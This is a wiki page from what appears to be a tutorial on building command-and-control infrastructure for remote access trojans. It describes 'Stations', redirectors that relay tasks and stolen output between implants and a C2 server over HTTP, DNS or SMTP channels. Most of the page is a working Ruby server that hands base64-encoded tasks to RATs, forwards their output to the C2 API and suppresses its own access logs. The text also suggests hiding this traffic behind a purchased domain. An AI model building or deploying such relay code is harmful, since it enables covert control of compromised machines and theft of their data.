## Stations
Stations are API servers that simply facilitate ingress and egress for active RATs. RATs communicate with Stations over "Channels". 

For example, if you bought "mysneakyc2.io", you could set up a Station that leverages <https://blog.mysneakyc2.io/> for HTTP(S) GET and POST methods to ingress and egress data. This would be a traditional HTTPS Channel. 

You could also set up an authoritative DNS server for the same domain and run another Station to create a DNS Channel, or set an MX record on the domain and create a SMTP Channel, etc. 

You can think of a Station like a radio tower, that is able to facilitate communication with RATs over various AM/FM Channels. The Channel is the actual medium used to transfer data. The Station and RAT have mirroring code to pass data on the desired Channel.

Sample Station with HTTP Channel:
```ruby
require 'uri'
require 'net/http'
require 'webrick'
include WEBrick

#comment the following patch to increase console logs
module WEBrick
  class HTTPServer
    def access_log(a, b, c)
      nil
    end
  end
end

#define a simple "Encryption" scheme. Base64 is used for testing
class Crypto
  require "base64"
  def enc(data)
    Base64.encode64(data)
  end

  def dec(data)
    Base64.decode64(data)
  end
end

server = WEBrick::HTTPServer.new :Port => 8080

class RestServlet < HTTPServlet::AbstractServlet
  def initialize(*args)
    @crypto = Crypto.new
    super(*args)
  end
  def do_GET(req,res)
    #get the RAT ID from a GET param called 'id'
    rat = Hash[URI::decode_www_form(req.query_string)]["id"]
    #get task from C2
    uri = URI("http://localhost:1337/api/rats/#{rat}/get_task")
    task = Net::HTTP.get_response(uri)
    #send RAT the encrypted instruction
    res.body = @crypto.enc(task.body)
  end

  def do_POST(req,res)
    #decrypt the response from the RAT
    task_io = @crypto.dec(req.body).split(':')
    task_id = task_io[0]
    task_output = task_io[1]
    uri = URI("http://localhost:1337/api/tasks/#{task_id}/task_io")
    #send output to the C2 server
    post_response = Net::HTTP.post(uri, task_output)
    #send back Task I/O
    res.body = post_response.body
  end
end

#send all trafic to our servlet
server.mount('/', RestServlet)
#define a trap to exit on CTRL-C
trap 'INT' do server.shutdown end
#start the Station!
server.start
```

Note that this Station uses base64 encoding as a standin for actual encryption. In a real Station, the encryption scheme will match the RAT so they can pass data securely.This Station functions similar to a traditional HTTP redirector.

Station code serves as a middleman between the selected Channel protocol and API calls to the C2 Server. For example, translating a DNS request for a TXT record for "dnscallback.mysneakydomain.io", into an API call to the C2 Server for the next instruction, and then returning the base64 encoded instruction in the TXT record back to the RAT. This design allows operators to easily tweak the C2 "profile" without modifying any code on the C2 Server. Operators only need to make modifications to the ingress and egress functions of the Station in order to modify the profile of the C2 traffic.

Now that we have covered the basic design for the Server and Stations, we can move on to writing our implants [Implant Design](obsidian://open?vault=Wiki&file=C2%20Design%2F1%20-%20Implant%20Design%2F0%20-%20Implant%20Design)